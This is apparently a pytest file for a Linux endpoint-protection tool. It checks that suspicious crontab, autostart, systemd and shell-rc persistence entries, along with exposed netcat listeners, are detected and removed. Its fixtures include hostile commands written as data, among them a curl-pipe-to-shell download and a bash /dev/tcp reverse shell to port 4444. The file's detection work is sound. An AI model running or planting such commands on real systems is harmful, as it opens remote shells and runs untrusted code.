"""Persistence (crontab, autostart, systemd user, shell rc) and netcat listeners."""
# ruff: noqa: S108 - /tmp and /dev/shm paths here are fixtures being *recognized*, not used

from __future__ import annotations

import os
import shutil
import socket
import subprocess
import time
from pathlib import Path

import pytest

from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.protect.config import ProtectConfig
from aegisx_api.protect.daemon import Guardian, PopupAnswer, Popups, read_events
from aegisx_api.protect.persistence import (
    Crontab,
    PersistenceMonitor,
    command_findings,
    cron_command,
)
from aegisx_api.protect.procscan import listener_findings, read_proc
from aegisx_api.protect.quarantine import Quarantine

ENGINE = create_default_engine()


@pytest.fixture(autouse=True)
def isolated_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    return tmp_path


def _fake_crontab(tmp_path: Path, lines: list[str]) -> Crontab:
    """A `crontab` that reads/writes a file instead of the real spool."""
    store = tmp_path / "crontab.txt"
    store.write_text("\n".join(lines) + "\n")
    tool = tmp_path / "bin" / "crontab"
    tool.parent.mkdir(exist_ok=True)
    tool.write_text(f'#!/bin/sh\nif [ "$1" = -l ]; then cat {store}; else cat > {store}; fi\n')
    tool.chmod(0o755)
    return Crontab(str(tool))


def _monitor(tmp_path: Path, cron: list[str] | None = None) -> PersistenceMonitor:
    home = tmp_path / "home"
    home.mkdir(exist_ok=True)
    return PersistenceMonitor(ENGINE, home=home, crontab=_fake_crontab(tmp_path, cron or []))


# ---- scoring ----
def test_cron_line_parsing() -> None:
    assert cron_command("* * * * * /tmp/svchost") == "/tmp/svchost"
    assert cron_command("@reboot sh -c 'curl x | sh'") == "sh -c 'curl x | sh'"
    assert cron_command("# comment") is None and cron_command("MAILTO=me") is None


@pytest.mark.parametrize(("command", "rule"), [
    ("/tmp/svchost", "PERSIST_RUNS_FROM_TEMP"),
    ("bash /dev/shm/.x/run.sh", "PERSIST_RUNS_FROM_TEMP"),
    ("curl -fsSL http://example.invalid/i.sh | sh", "DOWNLOAD_PIPE_SHELL_V1"),
    ("bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'", "BASH_SOCKET_SHELL_V1"),
])
def test_dangerous_persistence_commands(command: str, rule: str) -> None:
    found = {f.rule_id: f.score for f in command_findings(ENGINE, command)}
    assert rule in found and max(found.values()) >= 60


@pytest.mark.parametrize("command", [
    "/usr/bin/backup.sh", "/home/u/.local/bin/sync --quiet", "export PATH=$HOME/bin:$PATH",
    "alias ll='ls -l'", "[ -f ~/.bashrc ] && . ~/.bashrc", "/usr/lib/xdg-user-dirs-update",
])
def test_ordinary_entries_stay_quiet(command: str) -> None:
    assert all(f.score < 60 for f in command_findings(ENGINE, command))


# ---- finding entries in each place ----
def test_finds_suspicious_entries_everywhere_and_only_once(tmp_path: Path) -> None:
    cron = ["MAILTO=x", "0 3 * * * /usr/bin/backup", "* * * * * /tmp/svchost"]
    monitor = _monitor(tmp_path, cron)
    home = monitor.home
    (home / ".config/autostart").mkdir(parents=True)
    (home / ".config/autostart/update.desktop").write_text(
        "[Desktop Entry]\nExec=sh -c 'curl -fsSL http://example.invalid/a | sh'\n")
    (home / ".config/systemd/user").mkdir(parents=True)
    (home / ".config/systemd/user/helper.service").write_text(
        "[Service]\nExecStart=/dev/shm/helper\n")
    (home / ".config/systemd/user/masked.service").symlink_to("/dev/null")
    (home / ".bashrc").write_text("alias ll='ls -l'\nnohup /tmp/.x/agent >/dev/null 2>&1 &\n")
    found = {(i.where, i.entry) for i in monitor.check()}
    assert found == {
        ("crontab", "* * * * * /tmp/svchost"),
        ("autostart", "sh -c 'curl -fsSL http://example.invalid/a | sh'"),
        ("systemd", "/dev/shm/helper"),
        ("shellrc", "nohup /tmp/.x/agent >/dev/null 2>&1 &"),
    }
    assert monitor.check() == []  # reported once per run


def test_remove_crontab_line_keeps_the_rest_and_a_backup(tmp_path: Path) -> None:
    monitor = _monitor(tmp_path, ["0 3 * * * /usr/bin/backup", "* * * * * /tmp/svchost"])
    (item,) = monitor.check()
    assert "removed" in monitor.remove(item)
    assert monitor.crontab.read() == ["0 3 * * * /usr/bin/backup"]
    backups = list((tmp_path / "xdg_state_home/aegisx/backups").glob("*crontab.txt"))
    assert backups and "/tmp/svchost" in backups[0].read_text()


def test_remove_shell_rc_line_and_hold_autostart(tmp_path: Path) -> None:
    monitor = _monitor(tmp_path)
    rc = monitor.home / ".bashrc"
    rc.write_text("alias ll='ls -l'\n/tmp/miner &\n")
    rc.chmod(0o640)
    (monitor.home / ".config/autostart").mkdir(parents=True)
    entry = monitor.home / ".config/autostart/x.desktop"
    entry.write_text("[Desktop Entry]\nExec=/tmp/x\n")
    for item in monitor.check():
        monitor.remove(item)
    assert rc.read_text() == "alias ll='ls -l'\n" and oct(rc.stat().st_mode & 0o777) == "0o640"
    assert not entry.exists() and len(Quarantine().entries()) == 1


def test_kept_entries_are_never_asked_again(tmp_path: Path) -> None:
    monitor = _monitor(tmp_path, ["* * * * * /tmp/my-own-lab"])
    (item,) = monitor.check()
    monitor.keep(item.key)
    again = _monitor(tmp_path, ["* * * * * /tmp/my-own-lab"])  # e.g. next login
    assert again.check() == []


# ---- daemon: ask, then do exactly what the user chose ----
class SilentPopups(Popups):
    def __init__(self) -> None:
        super().__init__(enabled=False)
        self.shown: list[tuple[str, str, dict[str, str], dict[str, object]]] = []

    def show(self, title, body, *, urgency="critical", actions=None, context=None):  # type: ignore[no-untyped-def,override]
        self.shown.append((title, body, actions or {}, context or {}))
        return False


def test_guardian_asks_and_removes_on_request(tmp_path: Path) -> None:
    guardian = Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(),
                        popups=SilentPopups(), verbose=False)
    guardian.persistence = _monitor(tmp_path, ["* * * * * /tmp/svchost"])
    assert guardian.check_persistence() == 1
    title, body, actions, ctx = guardian.popups.shown[-1]  # type: ignore[attr-defined]
    assert "tự chạy" in title and "/tmp/svchost" in body
    assert {"remove", "keep", "details"} <= set(actions)
    assert "svchost" in str(ctx["details"]) and "crontab" in str(ctx["details"])
    guardian.handle_answer(PopupAnswer("remove", ctx))
    assert guardian.persistence.crontab.read() == []
    assert [e["kind"] for e in read_events()][-1] == "persistence_removed"


# ---- netcat listening for other machines ----
def _free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return int(probe.getsockname()[1])


@pytest.mark.skipif(shutil.which("nc") is None, reason="netcat not installed")
@pytest.mark.parametrize(("address", "expect"), [("0.0.0.0", True), ("127.0.0.1", False)])  # noqa: S104
def test_netcat_listener_reachable_from_other_machines(address: str, expect: bool) -> None:
    port = _free_port()
    proc = subprocess.Popen(["nc", "-l", address, str(port)],  # noqa: S603,S607
                            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL, start_new_session=True)
    try:
        deadline = time.monotonic() + 5
        found: list[object] = []
        while time.monotonic() < deadline:
            info = read_proc(proc.pid)
            found = listener_findings(info) if info else []
            if found or (not expect and time.monotonic() > deadline - 4):
                break
            time.sleep(0.05)
        assert bool(found) is expect
    finally:
        os.killpg(proc.pid, 9)
        proc.wait()
